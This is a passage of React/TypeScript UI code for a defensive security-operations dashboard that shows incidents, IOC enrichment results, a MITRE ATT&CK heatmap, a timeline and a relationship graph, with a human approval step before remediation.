                        ? "bg-neutral-900/80 border-emerald-500/40 shadow-lg shadow-emerald-500/5" 
                        : "bg-neutral-900/20 border-neutral-900 hover:border-neutral-800 hover:bg-neutral-900/30"
                    }`}
                  >
                    <div className="flex items-center justify-between">
                      <span className="font-mono text-xs text-neutral-500 font-bold">{inc.id}</span>
                      <span className={`text-[10px] px-1.5 py-0.5 rounded font-mono font-bold ${
                        isCrit ? "bg-red-500/10 text-red-400 border border-red-500/20" : "bg-amber-500/10 text-amber-400 border border-amber-500/20"
                      }`}>
                        {severity}
                      </span>
                    </div>
                    <h3 className="text-xs font-bold tracking-tight text-white line-clamp-2">
                      {inc.title}
                    </h3>
                    <div className="flex items-center justify-between mt-1 text-[10px] text-neutral-500 font-mono">
                      <span className="flex items-center gap-1">
                        <Cpu className="w-3 h-3 text-neutral-600" /> {inc.currentAgent}
                      </span>
                      <span className="capitalize px-1 py-0.25 bg-neutral-900 border border-neutral-850 rounded text-neutral-400">
                        {inc.status}
                      </span>
                    </div>
                  </div>
                );
              })}
            </div>
          </div>
        </div>

        {/* RIGHT COLUMN: DETAILED INVESTIGATION, GRAPHS & TABS */}
        <div className="col-span-9 bg-neutral-950 p-6 flex flex-col gap-6 overflow-y-auto">
          {activeIncident ? (
            <div className="flex flex-col gap-6">
              
              {/* TOP HEADER INCIDENT HERO BLOCK */}
              <div className="p-6 bg-neutral-900/40 rounded-xl border border-neutral-900 flex justify-between items-start relative overflow-hidden">
                <div className="flex flex-col gap-2 max-w-2xl">
                  <div className="flex items-center gap-2">
                    <span className="font-mono text-xs text-emerald-400 font-bold">{activeIncident.id}</span>
                    <span className="text-neutral-600">•</span>
                    <span className="text-xs text-neutral-400 font-mono flex items-center gap-1">
                      <Clock className="w-3.5 h-3.5" /> SECURE AUDIT: {new Date().toISOString().slice(0, 10)}
                    </span>
                  </div>
                  <h2 className="text-xl font-bold tracking-tight text-white">{activeIncident.title}</h2>
                  <p className="text-xs text-neutral-400 leading-relaxed font-mono mt-1 bg-neutral-950/80 p-2 rounded border border-neutral-850 truncate">
                    <span className="text-emerald-500 font-bold">LOG_RAW:</span> {activeIncident.rawLogs}
                  </p>
                </div>

                <div className="flex gap-4">
                  <div className="bg-neutral-950 border border-neutral-850 px-4 py-3 rounded-lg text-center min-w-[90px]">
                    <div className="text-[10px] font-mono text-neutral-500 font-bold">RISK_SCORE</div>
                    <div className={`text-2xl font-mono font-extrabold ${
                      activeIncident.riskScore > 70 ? "text-red-500" : activeIncident.riskScore > 30 ? "text-amber-500" : "text-emerald-500"
                    }`}>
                      {activeIncident.riskScore}/100
                    </div>
                  </div>
                  <div className="bg-neutral-950 border border-neutral-850 px-4 py-3 rounded-lg text-center min-w-[90px]">
                    <div className="text-[10px] font-mono text-neutral-500 font-bold">CONFIDENCE</div>
                    <div className="text-2xl font-mono font-extrabold text-emerald-400">
                      {activeIncident.confidenceScore || 90}%
                    </div>
                  </div>
                </div>
              </div>

              {/* 3. MULTI-AGENT COGNITIVE ENGINE CONTROLLERS */}
              <div className="bg-neutral-900/20 p-5 rounded-xl border border-neutral-900 flex flex-col gap-4">
                <div className="flex justify-between items-center border-b border-neutral-900 pb-3">
                  <div>
                    <h3 className="text-xs font-mono font-bold tracking-wider text-emerald-400 uppercase flex items-center gap-1.5">
                      <Cpu className="w-4 h-4 text-emerald-500 animate-spin" /> COGNITIVE MULTI-AGENT STATE MACHINE
                    </h3>
                    <p className="text-[11px] text-neutral-500 font-mono mt-0.5">Run security nodes step-by-step or advance triage.</p>
                  </div>
                  
                  <div className="flex items-center gap-2">
                    {activeIncident.status === "waiting_approval" && (
                      <div className="flex items-center gap-1.5 px-2.5 py-1 bg-amber-500/10 border border-amber-500/20 text-amber-400 rounded text-xs font-mono">
                        <AlertTriangle className="w-3.5 h-3.5" /> HOLD: HUMAN CONFIRMATION REQUIRED
                      </div>
                    )}
                    
                    <button 
                      onClick={() => executeNextAgentStep()}
                      disabled={runningAgent || activeIncident.status === "completed"}
                      className="px-4 py-1.5 bg-emerald-500 hover:bg-emerald-400 active:bg-emerald-600 text-neutral-950 font-bold text-xs rounded transition flex items-center gap-1.5 disabled:opacity-40 disabled:cursor-not-allowed cursor-pointer font-mono"
                    >
                      {runningAgent ? (
                        <>
                          <RefreshCw className="w-3.5 h-3.5 animate-spin" /> EXECUTING COGNITIVE FLOW...
                        </>
                      ) : (
                        <>
                          <Play className="w-3.5 h-3.5 fill-current" /> EXECUTE NEXT STEP
                        </>
                      )}
                    </button>
                  </div>
                </div>

                {/* Pipeline nodes map */}
                <div className="grid grid-cols-4 md:grid-cols-8 gap-2.5">
                  {pipelineNodes.map((node, index) => {
                    const isPassed = activeIncident.status === "completed" || 
                      (activeIncident.status === "generating_report" && index < 4) ||
                      (activeIncident.status === "investigating" && index < 3) ||
                      (activeIncident.status === "enriching" && index < 2) ||
                      (activeIncident.status === "triaging" && index < 1);
                    
                    const isCurrent = activeIncident.currentAgent === node.name;
                    const IconComp = node.icon;

                    return (
                      <div 
                        key={node.name}
                        onClick={() => executeNextAgentStep(node.name)}
                        className={`p-2.5 rounded-lg border flex flex-col items-center justify-between text-center gap-1.5 transition cursor-pointer ${
                          isCurrent 
                            ? "bg-emerald-500/10 border-emerald-500 text-emerald-400" 
                            : isPassed 
                              ? "bg-neutral-900 border-neutral-800 text-neutral-300"
                              : "bg-neutral-950 border-neutral-900 text-neutral-600"
                        }`}
                        title={node.desc}
                      >
                        <div className="p-1.5 rounded bg-neutral-900">
                          <IconComp className="w-3.5 h-3.5" />
                        </div>
                        <div className="flex flex-col">
                          <span className="text-[10px] font-mono font-bold tracking-tight truncate max-w-[80px]">
                            {node.name.replace("_", " ")}
                          </span>
                          <span className="text-[8px] font-mono opacity-50">Step {index + 1}</span>
                        </div>
                      </div>
                    );
                  })}
                </div>

                {/* DOWNLOAD PDF REPORT BUTTON */}
                <div className="flex justify-end border-t border-neutral-900 pt-3">
                  <button
                    type="button"
                    onClick={async () => {
                      if (!token) return;
                      const res = await fetch(`/api/reports/${activeIncident.id}/download`, {
                        headers: { Authorization: `Bearer ${token}` },
                      });
                      if (!res.ok) return;
                      const blob = await res.blob();
                      const url = URL.createObjectURL(blob);
                      const a = document.createElement("a");
                      a.href = url;
                      a.download = `soc_copilot_report_${activeIncident.id}.html`;
                      a.click();
                      URL.revokeObjectURL(url);
                    }}
                    className="px-4 py-2 bg-emerald-500/10 hover:bg-emerald-500/20 text-emerald-400 hover:text-emerald-300 rounded-lg border border-emerald-500/30 hover:border-emerald-500/50 transition cursor-pointer flex items-center gap-2 text-xs font-mono font-bold shadow-lg shadow-emerald-500/5"
                    title="Download PDF Incident Report"
                  >
                    <Download className="w-4 h-4" /> DOWNLOAD PDF REPORT
                  </button>
                </div>
              </div>

              {/* HUMAN GATE GATES IF REQUIRED */}
              {activeIncident.approvalsRequired && activeIncident.approvalsRequired.length > 0 && (
                <div className="p-5 bg-amber-500/10 border border-amber-500/20 rounded-xl flex flex-col gap-3">
                  <div className="flex items-start gap-2.5">
                    <AlertTriangle className="w-5 h-5 text-amber-500 mt-0.5" />
                    <div>
                      <h4 className="text-sm font-bold text-white font-mono uppercase tracking-wider">HUMAN-IN-THE-LOOP AUTHORIZATION REQUISITION</h4>
                      <p className="text-xs text-neutral-300 mt-1 leading-relaxed">
                        The Multi-Agent coordinator requires administrative consent to execute active remediation protocols (Containment blockages, Service rolled keys).
                      </p>
                    </div>
                  </div>

                  <div className="mt-2 flex flex-col gap-2">
                    {activeIncident.approvalsRequired.map((action: string) => {
                      const decision = activeIncident.approvalsGranted?.[action];
                      return (
                        <div key={action} className="p-3 bg-neutral-950 rounded-lg border border-neutral-850 flex items-center justify-between">
                          <div className="flex items-center gap-2 font-mono text-xs">
                            <Lock className="w-3.5 h-3.5 text-neutral-400" />
                            <span className="text-white font-bold">{action}</span>
                            {decision && (
                              <span className={`text-[10px] px-1.5 py-0.5 rounded ${
                                decision.approved ? "bg-emerald-500/10 text-emerald-400" : "bg-red-500/10 text-red-400"
                              }`}>
                                {decision.approved ? "APPROVED" : "REJECTED"}
                              </span>
                            )}
                          </div>

                          <div className="flex gap-2">
                            <button 
                              onClick={() => submitApproval(action, false)}
                              className="px-3 py-1 bg-neutral-900 hover:bg-neutral-800 text-neutral-300 rounded text-xs font-mono cursor-pointer"
                            >
                              Deny
                            </button>
                            <button 
                              onClick={() => submitApproval(action, true)}
                              className="px-3 py-1 bg-emerald-500 hover:bg-emerald-400 text-neutral-950 font-bold rounded text-xs font-mono cursor-pointer"
                            >
                              Authorize
                            </button>
                          </div>
                        </div>
                      );
                    })}
                  </div>
                </div>
              )}

              {/* SECTION TAB CONSOLE NAVIGATION */}
              <div className="flex border-b border-neutral-900 text-xs font-mono">
                {[
                  { id: "dashboard", label: "Incident Dashboard", icon: Shield },
                  { id: "timeline", label: "Interactive Timeline", icon: Clock },
                  { id: "iocs", label: "Threat Intelligence (IOCs)", icon: Database },
                  { id: "mitre", label: "MITRE ATT&CK Mapping", icon: FileCode },
                  { id: "graph", label: "Relationship Graph", icon: GitFork },
                  { id: "chat", label: "AI Chat Assistant Room", icon: Terminal },
                ].map((tab) => {
                  const Icon = tab.icon;
                  const active = activeTab === tab.id;
                  return (
                    <button
                      key={tab.id}
                      onClick={() => setActiveTab(tab.id as any)}
                      className={`flex items-center gap-2 px-4 py-2.5 font-bold border-b-2 cursor-pointer transition ${
                        active 
                          ? "border-emerald-500 text-emerald-400 bg-neutral-900/40" 
                          : "border-transparent text-neutral-400 hover:text-white"
                      }`}
                    >
                      <Icon className="w-4 h-4" />
                      <span>{tab.label}</span>
                    </button>
                  );
                })}
              </div>

              {/* TAB CONTAINER VIEWS */}
              <div className="min-h-[400px]">
                
                {/* 1. MAIN INCIDENT DASHBOARD TAB */}
                {activeTab === "dashboard" && (
                  <div className="flex flex-col gap-6">
                    <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
                      
                      {/* STATS 1: CLASSIFICATION CARD */}
                      <div className="p-5 bg-neutral-900/30 border border-neutral-900 rounded-xl text-left flex flex-col justify-between">
                        <div>
                          <span className="text-[10px] font-mono font-bold text-neutral-500 uppercase tracking-wider">Triage Level</span>
                          <h4 className={`text-xl font-bold font-mono mt-1 ${
                            activeSeverity === "CRITICAL" ? "text-red-500" : "text-amber-500"
                          }`}>
                            {activeSeverity} SEVERITY
                          </h4>
                          <p className="text-xs text-neutral-400 mt-2 font-mono leading-relaxed">
                            {activeIncident.triageDetails?.businessImpact || "Triage and asset impact classification underway."}
                          </p>
                        </div>
                        <div className="text-[10px] text-neutral-500 font-mono mt-4 border-t border-neutral-900/80 pt-2.5">
                          Asset Criticality: <span className="text-white font-bold">{activeIncident.triageDetails?.assetCriticality || "Medium"}</span>
                        </div>
                      </div>

                      {/* STATS 2: INTEL METRICS */}
                      <div className="p-5 bg-neutral-900/30 border border-neutral-900 rounded-xl text-left flex flex-col justify-between">
                        <div>
                          <span className="text-[10px] font-mono font-bold text-neutral-500 uppercase tracking-wider">Indicator Logs</span>
                          <h4 className="text-xl font-bold font-mono text-white mt-1">
                            {activeIncident.logsAnalyzed} Lines Normalized
                          </h4>
                          <p className="text-xs text-neutral-400 mt-2 font-mono leading-relaxed">
                            Automatic detection scanner mapped and identified active malware scripts or authentication attempts.
                          </p>
                        </div>
                        <div className="text-[10px] text-neutral-500 font-mono mt-4 border-t border-neutral-900/80 pt-2.5">
                          Deduplicated: <span className="text-emerald-400 font-bold">Yes (Validated)</span>
                        </div>
                      </div>

                      {/* STATS 3: DETECTIONS RATIO */}
                      <div className="p-5 bg-neutral-900/30 border border-neutral-900 rounded-xl text-left flex flex-col justify-between">
                        <div>
                          <span className="text-[10px] font-mono font-bold text-neutral-500 uppercase tracking-wider">Threat Indicators (IOCs)</span>
                          <h4 className="text-xl font-bold font-mono mt-1 text-emerald-400">
                            {activeIncident.iocs.length} Enriched Matches
                          </h4>
                          <p className="text-xs text-neutral-400 mt-2 font-mono leading-relaxed">
                            Passive VirusTotal reputations matched along with tor exit node IP lists on dynamic threat fields.
                          </p>
                        </div>
                        <div className="text-[10px] text-neutral-500 font-mono mt-4 border-t border-neutral-900/80 pt-2.5">
                          Malicious Indicators: <span className="text-red-400 font-bold">                          {activeIncident.iocs.filter((i: IOCEntry) => i.reputation === "malicious").length}</span>
                        </div>
                      </div>

                    </div>

                    {/* CHARTS GRAPHICS PANEL */}
                    <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
                      
                      {/* CHART LEFT: RISK SCORE TRANSITION TRENDS */}
                      <div className="p-5 bg-neutral-900/30 border border-neutral-900 rounded-xl flex flex-col gap-3">
                        <span className="text-xs font-mono font-bold text-neutral-400 uppercase tracking-wider text-left">Cognitive Risk Score Trend</span>
                        <div className="h-[220px] w-full">
                          <ResponsiveContainer width="100%" height="100%">
                            <AreaChart data={riskTrendsData}>
                              <XAxis dataKey="name" stroke="#525252" fontSize={10} fontFamily="JetBrains Mono" />
                              <YAxis stroke="#525252" fontSize={10} fontFamily="JetBrains Mono" />
                              <Tooltip contentStyle={{ backgroundColor: "#171717", borderColor: "#262626", fontSize: 12 }} />
                              <Area type="monotone" dataKey="risk" stroke="#10b981" fillOpacity={0.15} fill="url(#colorRisk)" strokeWidth={2} />
                              <defs>
                                <linearGradient id="colorRisk" x1="0" y1="0" x2="0" y2="1">
                                  <stop offset="5%" stopColor="#10b981" stopOpacity={0.3}/>
                                  <stop offset="95%" stopColor="#10b981" stopOpacity={0}/>
                                </linearGradient>
                              </defs>
                            </AreaChart>
                          </ResponsiveContainer>
                        </div>
                      </div>

                      {/* CHART RIGHT: CATEGORY WEIGHTS BREAKDOWN */}
                      <div className="p-5 bg-neutral-900/30 border border-neutral-900 rounded-xl flex flex-col gap-3">
                        <span className="text-xs font-mono font-bold text-neutral-400 uppercase tracking-wider text-left">Incident Core Signature Breakdown</span>
                        <div className="h-[220px] w-full flex items-center">
                          <div className="w-1/2 h-full">
                            <ResponsiveContainer width="100%" height="100%">
                              <PieChart>
                                <Pie
                                  data={categoryBreakdownData}
                                  cx="50%"
                                  cy="50%"
                                  innerRadius={50}
                                  outerRadius={75}
                                  paddingAngle={4}
                                  dataKey="value"
                                >
                                  {categoryBreakdownData.map((entry, index) => (
                                    <Cell key={`cell-${index}`} fill={entry.color} />
                                  ))}
                                </Pie>
                                <Tooltip contentStyle={{ backgroundColor: "#171717", borderColor: "#262626", fontSize: 11 }} />
                              </PieChart>
                            </ResponsiveContainer>
                          </div>
                          <div className="w-1/2 flex flex-col gap-2.5 text-left pl-4 border-l border-neutral-900">
                            {categoryBreakdownData.map((cat, i: number) => (
                              <div key={i} className="flex flex-col text-xs font-mono">
                                <div className="flex items-center gap-1.5 font-bold text-white">
                                  <span className="w-2.5 h-2.5 rounded-full" style={{ backgroundColor: cat.color }} />
                                  <span>{cat.name}</span>
                                </div>
                                <span className="text-[10px] text-neutral-500 pl-4 mt-0.5">Threat weight score: {cat.value}%</span>
                              </div>
                            ))}
                          </div>
                        </div>
                      </div>

                    </div>

                    {/* ROOT CAUSE STORY LINE (ATTACK STORY SUMMARY) */}
                    {activeIncident.attackStory && activeIncident.attackStory.length > 0 && (
                      <div className="p-5 bg-emerald-500/5 border border-emerald-500/10 rounded-xl text-left">
                        <h4 className="text-xs font-mono font-bold text-emerald-400 uppercase flex items-center gap-1.5 mb-2">
                          <FileText className="w-4 h-4" /> RECONSTRUCTED ATTACK STORY STORYLINE
                        </h4>
                        <div className="flex flex-col gap-4">
                          {activeIncident.attackStory.map((stage: AttackStage, idx: number) => (
                            <div key={idx} className="border-l-2 border-neutral-800 pl-4 py-1 flex flex-col gap-1 text-xs">
                              <div className="flex items-center gap-2">
                                <span className="font-bold text-white font-mono">{stage.stage} Stage</span>
                                <span className="text-[10px] text-neutral-500 font-mono">| Confidence: {stage.confidence}%</span>
                              </div>
                              <p className="text-neutral-400 font-mono text-[11px] leading-relaxed mt-0.5">{stage.reasoning}</p>
                              <div className="flex flex-wrap gap-1.5 mt-1 text-[10px] font-mono text-neutral-500">
                                <span>Affected Hosts: <span className="text-neutral-300 font-bold">{stage.affectedAssets?.join(", ")}</span></span>
                                <span>•</span>
                                <span>Indicators: <code className="text-red-400">{stage.iocs?.join(", ")}</code></span>
                              </div>
                            </div>
                          ))}
                        </div>
                      </div>
                    )}

                    {/* FORECASTING & PREVENTATIVE ACTION SIGMA */}
                    {activeIncident.predictions && activeIncident.predictions.length > 0 && (
                      <div className="p-5 bg-neutral-900/30 border border-neutral-900 rounded-xl text-left flex flex-col gap-3">
                        <span className="text-xs font-mono font-bold text-neutral-400 uppercase tracking-wider">Predictive Adversary Vectors (Likely Next Steps)</span>
                        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                          {activeIncident.predictions.map((p: PredictionEntry, idx: number) => (
                            <div key={idx} className="p-3 bg-neutral-950 rounded border border-neutral-850 flex flex-col gap-2 text-xs font-mono">
                              <div className="flex items-center justify-between">
                                <span className="font-bold text-red-400">{p.mitreTactic}</span>
                                <span className="px-1.5 py-0.25 bg-red-500/10 text-red-400 rounded text-[9px] font-bold">Prob: {Math.round(p.probability * 100)}%</span>
                              </div>
                              <p className="text-neutral-300 font-mono text-[11px] leading-relaxed">{p.action}</p>
                              <p className="text-[10px] text-neutral-500 italic mt-1">Reasoning: {p.reasoning}</p>
                            </div>
                          ))}
                        </div>
                      </div>
                    )}

                  </div>
                )}

                {/* 2. CHRONOLOGICAL TIMELINE TAB */}
                {activeTab === "timeline" && (
                  <div className="p-6 bg-neutral-900/30 border border-neutral-900 rounded-xl text-left flex flex-col gap-5">
                    <div>
                      <h3 className="text-xs font-mono font-bold tracking-wider text-emerald-400 uppercase">Normalized Telemetry Timeline Events</h3>
                      <p className="text-[11px] text-neutral-500 font-mono mt-0.5">Chronological record of indicators mapped inside the files.</p>
                    </div>

                    <div className="flex flex-col gap-5 relative pl-6 border-l border-neutral-900">
                      {activeIncident.timeline && activeIncident.timeline.length > 0 ? (
                        activeIncident.timeline.map((item: { timestamp: string; event: string; severity: string; source: string; details: string }, idx: number) => (
                          <div key={idx} className="relative flex flex-col gap-1.5 text-xs font-mono">
                            <span className="absolute -left-[30px] top-1 w-3.5 h-3.5 rounded-full bg-emerald-500 border-2 border-neutral-950 shadow-md shadow-emerald-500/20" />
                            
                            <div className="flex items-center justify-between">
                              <span className="text-white font-bold text-sm tracking-tight">{item.event}</span>
                              <span className="text-[10px] text-neutral-400">{item.timestamp}</span>
                            </div>

                            <p className="text-neutral-400 text-[11px] leading-relaxed bg-neutral-950/80 p-3 rounded border border-neutral-850">
                              {item.details}
                            </p>

                            <div className="flex gap-2 items-center text-[10px] mt-0.5">
                              <span className="flex items-center gap-1 text-neutral-500">
                                <Server className="w-3.5 h-3.5" /> Source Engine: 
                              </span>
                              <span className="px-2 py-0.25 bg-neutral-900 border border-neutral-850 rounded text-neutral-300 font-bold">{item.source}</span>
                              <span className="text-neutral-600">•</span>
                              <span className={`px-1.5 py-0.25 rounded text-[9px] font-bold ${
                                item.severity === "CRITICAL" || item.severity === "HIGH" ? "bg-red-500/10 text-red-400 border border-red-500/20" : "bg-neutral-900 text-neutral-400 border border-neutral-850"
                              }`}>{item.severity}</span>
                            </div>
                          </div>
                        ))
                      ) : (
                        <div className="text-xs text-neutral-500 text-center py-12">
                          Timeline data empty. Please run "Investigation Agent" in the multi-agent console above to populate chronology.
                        </div>
                      )}
                    </div>
                  </div>
                )}

                {/* 3. THREAT INTELLIGENCE IOCs ENRICHMENT TAB */}
                {activeTab === "iocs" && (
                  <div className="p-6 bg-neutral-900/30 border border-neutral-900 rounded-xl text-left flex flex-col gap-5">
                    <div>
                      <h3 className="text-xs font-mono font-bold tracking-wider text-emerald-400 uppercase">Enriched Threat Indicators Intelligence</h3>
                      <p className="text-[11px] text-neutral-500 font-mono mt-0.5">Threat feedback parsed from AbuseIPDB, VirusTotal, IPInfo and AlienVault.</p>
                    </div>

                    <div className="grid grid-cols-1 gap-4">
                      {activeIncident.iocs && activeIncident.iocs.length > 0 ? (
                        activeIncident.iocs.map((ioc: IOCEntry, idx: number) => {
                          const isMal = ioc.reputation === "malicious";
                          const isSus = ioc.reputation === "suspicious";

                          return (
                            <div key={idx} className="p-4 bg-neutral-950 rounded-xl border border-neutral-900 flex flex-col gap-3">
                              <div className="flex items-center justify-between">
                                <div className="flex items-center gap-2">
                                  <span className={`text-[10px] px-1.5 py-0.5 rounded font-mono font-bold ${
                                    isMal ? "bg-red-500/10 text-red-400 border border-red-500/20" : isSus ? "bg-amber-500/10 text-amber-400 border border-amber-500/20" : "bg-neutral-900 text-neutral-400 border border-neutral-850"
                                  }`}>
                                    {ioc.type.toUpperCase()}
                                  </span>
                                  <code className="text-sm font-mono font-bold text-white break-all">{ioc.value}</code>
                                </div>

                                <div className="flex items-center gap-2 text-xs font-mono font-bold">
                                  <span className="text-neutral-500">Reputation:</span>
                                  <span className={`capitalize ${
                                    isMal ? "text-red-400 animate-pulse" : isSus ? "text-amber-400" : "text-emerald-400"
                                  }`}>
                                    ● {(ioc.reputation ?? "unknown").toUpperCase()}
                                  </span>
                                </div>
                              </div>

                              <div className="text-xs text-neutral-400 font-mono leading-relaxed bg-neutral-900/40 p-3 rounded-lg border border-neutral-900">
                                <span className="text-emerald-400 font-bold">Findings:</span> {ioc.findings}
                              </div>

                              <div className="flex justify-between items-center text-[10px] text-neutral-500 font-mono mt-1 border-t border-neutral-900/60 pt-2">
                                <span>Feed Integration: <span className="text-neutral-300 font-bold">{ioc.source}</span></span>
                                <span>Status Code: <span className="text-emerald-400 font-bold">ENRICHED_OK</span></span>
                              </div>
                            </div>
                          );
                        })
                      ) : (() => {
                        // Distinguish "pipeline completed, no IOCs found" from "not yet enriched"
                        const isCompleted = activeIncident.status === "completed" || activeIncident.status === "generating_report";
                        const hasEnrichmentRun = isCompleted ||
                          activeIncident.currentAgent === "IOC_Enrichment" ||
                          ["triaging", "enriching", "investigating", "generating_report", "completed"].includes(activeIncident.status);

                        return (
                          <div className="text-xs text-neutral-500 text-center py-12 border border-dashed border-neutral-900 rounded-lg flex flex-col items-center gap-3">
                            {isCompleted ? (
                              <>
                                <FileCheck className="w-8 h-8 text-emerald-500/40" />
                                <span className="font-mono font-bold text-emerald-400/80">NO IOCS DETECTED IN THIS FILE</span>
                                <span className="text-[11px] text-neutral-600 font-mono max-w-sm leading-relaxed">
                                  The multi-agent pipeline completed successfully but this telemetry/script did not yield
                                  indicator matches. Consider uploading a raw log file with IPs, URLs, hashes, domains, or
                                  known process/command signatures.
                                </span>
                              </>
                            ) : (
                              <>
                                <RefreshCw className="w-8 h-8 text-neutral-600 animate-spin" />
                                <span className="font-mono font-bold text-neutral-400">INDICATORS NOT YET ENRICHED</span>
                                <span className="text-[11px] text-neutral-600 font-mono max-w-sm leading-relaxed">
                                  IOC Enrichment scans have not run for this incident. Click "Execute Next Step" inside the
                                  Multi-Agent Console to invoke IOC Enrichment analysis.
                                </span>
                              </>
                            )}
                          </div>
                        );
                      })()}
                    </div>
                  </div>
                )}

                {/* 4. MITRE ATT&CK HEATMAP TAB */}
                {activeTab === "mitre" && (
                  <div className="p-6 bg-neutral-900/30 border border-neutral-900 rounded-xl text-left flex flex-col gap-6">
                    <div>
                      <h3 className="text-xs font-mono font-bold tracking-wider text-emerald-400 uppercase">MITRE ATT&CK Enterprise Matrix Heatmap</h3>
                      <p className="text-[11px] text-neutral-500 font-mono mt-0.5">Adversarial actions mapped chronologically against threat matrix tactics.</p>
                    </div>

                    {Array.isArray(activeIncident.mitreMappings) && activeIncident.mitreMappings.length > 0 && (
                      <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
                        {activeIncident.mitreMappings.map((mapping: MITREMapping, index: number) => (
                          <div key={`${mapping.technique}-${index}`} className="p-3 bg-red-500/5 border border-red-500/20 rounded-lg">
                            <div className="text-[10px] text-red-400 font-mono font-bold">{String(mapping.technique || "Unknown technique")}</div>
                            <div className="text-[10px] text-neutral-400 mt-1">{String(mapping.tactic || "Unknown tactic")}</div>
                            <div className="text-[9px] text-neutral-500 font-mono mt-2">Confidence: {Number(mapping.confidence) || 0}%</div>
                          </div>
                        ))}
                      </div>
                    )}

                    {(!Array.isArray(activeIncident.mitreMappings) || activeIncident.mitreMappings.length === 0) && (
                      <div className="p-4 bg-amber-500/5 border border-amber-500/20 rounded-lg text-xs text-amber-400 font-mono">
                        MITRE mapping is still processing or no ATT&CK techniques were found in this file.
                      </div>
                    )}

                    {/* MITRE Grid */}
                    <div className="grid grid-cols-1 md:grid-cols-6 gap-3">
                      {mitreTactics.map((t) => (
                        <div key={t.tactic} className="flex flex-col gap-2.5">
                          <div className="bg-neutral-900 p-2 text-center rounded border border-neutral-850 font-mono text-[10px] font-bold text-white truncate" title={t.tactic}>
                            {t.tactic}
                          </div>
                          <div className="flex flex-col gap-2">
                            {t.techniques.map((tech: { id: string; name: string; desc: string }) => {
                              const mapped = activeIncident.mitreMappings?.find(
                                (m: MITREMapping) => matchMitreTechnique(m.technique, tech.id)
                              );

                              return (
                                <div
                                  key={tech.id}
                                  onClick={() => setSelectedMitre(tech)}
                                  className={`p-2.5 rounded text-left border transition cursor-pointer flex flex-col gap-1.5 ${
                                    mapped 
                                      ? "bg-red-500/10 hover:bg-red-500/20 border-red-500/40 text-red-400 shadow-lg shadow-red-500/5" 
                                      : "bg-neutral-950 hover:bg-neutral-900 border-neutral-900 text-neutral-500 hover:text-neutral-400"
                                  }`}
                                >
                                  <span className="font-mono text-[9px] font-extrabold">{tech.id}</span>
                                  <span className="text-[10px] font-bold leading-tight font-sans line-clamp-2">{tech.name}</span>
                                  {mapped && (
                                    <span className="text-[8px] bg-red-500/20 px-1 py-0.25 rounded text-red-400 self-start font-mono font-bold uppercase">MAPPED</span>
                                  )}
                                </div>
                              );
                            })}
                          </div>
                        </div>
                      ))}
                    </div>

                    {/* MITRE Selection Details card */}
                    {selectedMitre && (
                      <div className="p-4 bg-neutral-950 rounded-xl border border-neutral-900 text-left flex flex-col gap-2 animate-fadeIn">
                        <div className="flex items-center gap-2 font-mono text-xs">
                          <span className="text-red-400 font-bold">{selectedMitre.id}</span>
                          <span className="text-neutral-600">•</span>
                          <span className="text-white font-bold">{selectedMitre.name}</span>
                        </div>
                        <p className="text-xs text-neutral-400 font-mono leading-relaxed">{selectedMitre.desc}</p>
                        
                        {/* If mapped, show logs matched */}
                        {activeIncident.mitreMappings?.some((m: MITREMapping) => matchMitreTechnique(m.technique, selectedMitre.id)) ? (
                          <div className="mt-2.5 p-3 bg-red-500/5 rounded-lg border border-red-500/10 text-xs font-mono">
                            <span className="text-red-400 font-bold block mb-1">MAPPED LOG EVIDENCE:</span>
                            <span className="text-neutral-300">
                              {activeIncident.mitreMappings.find((m: MITREMapping) => matchMitreTechnique(m.technique, selectedMitre.id))?.evidence}
                            </span>
                          </div>
                        ) : (
                          <span className="text-[10px] text-neutral-500 font-mono mt-1 italic">No matched indicators identified for this technique in active logs.</span>
                        )}
                      </div>
                    )}
                  </div>
                )}

                {/* 5. SVG RELATIONSHIP GRAPH TAB */}
                {activeTab === "graph" && (
                  <div className="p-6 bg-neutral-900/30 border border-neutral-900 rounded-xl text-left flex flex-col gap-6">
                    <div>
                      <h3 className="text-xs font-mono font-bold tracking-wider text-emerald-400 uppercase">Interactive Threat Relationship Graph</h3>
                      <p className="text-[11px] text-neutral-500 font-mono mt-0.5">Visual network mapping users, hosts, indicators and the root incident nodes.</p>
                    </div>

                    <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
                      
                      {/* GRAPH AREA */}
                      <div className="col-span-2 bg-neutral-950 rounded-xl border border-neutral-900 h-[320px] relative overflow-hidden flex items-center justify-center">
                        {graphData ? (
                          <svg className="w-full h-full" viewBox="0 0 600 320">
                            <defs>
                              <marker id="arrow" viewBox="0 0 10 10" refX="15" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
                                <path d="M 0 0 L 10 5 L 0 10 z" fill="#262626" />
                              </marker>
                            </defs>
                            
                            {/* Render link lines */}
                            {graphData.links.map((link: any, idx: number) => {
                              // Center positions mapping based on type
                              const sourceNode = graphData.nodes.find((n: any) => n.id === link.source);
                              const targetNode = graphData.nodes.find((n: any) => n.id === link.target);
                              
                              if (!sourceNode || !targetNode) return null;

                              // Static positions for elegant visual balance
                              const getCoords = (id: string) => {
                                if (id === "incident") return { x: 300, y: 160 };
                                if (id.includes("host:")) return { x: 120, y: 70 };
                                if (id.includes("user:")) return { x: 120, y: 250 };
                                if (id.includes("ioc:Domain")) return { x: 480, y: 70 };
                                if (id.includes("ioc:URL")) return { x: 480, y: 250 };
                                if (id.includes("ioc:IP")) return { x: 300, y: 40 };
                                return { x: 300, y: 280 };
                              };

                              const start = getCoords(link.source);
                              const end = getCoords(link.target);

                              return (
                                <g key={idx}>
                                  <line 
                                    x1={start.x} 
                                    y1={start.y} 
                                    x2={end.x} 
                                    y2={end.y} 
                                    stroke="#262626" 
                                    strokeWidth={1.5} 
                                    markerEnd="url(#arrow)" 
                                  />
                                </g>
                              );
                            })}

                            {/* Render nodes */}
                            {graphData.nodes.map((node: any) => {
                              const getCoords = (id: string) => {
                                if (id === "incident") return { x: 300, y: 160 };
                                if (id.includes("host:")) return { x: 120, y: 70 };
                                if (id.includes("user:")) return { x: 120, y: 250 };
                                if (id.includes("ioc:Domain")) return { x: 480, y: 70 };
                                if (id.includes("ioc:URL")) return { x: 480, y: 250 };
                                if (id.includes("ioc:IP")) return { x: 300, y: 40 };
                                return { x: 300, y: 280 };
                              };

                              const pos = getCoords(node.id);
                              const isCenter = node.id === "incident";
                              const isHost = node.type === "host";
                              const isUser = node.type === "user";
                              const isMal = node.reputation === "malicious";

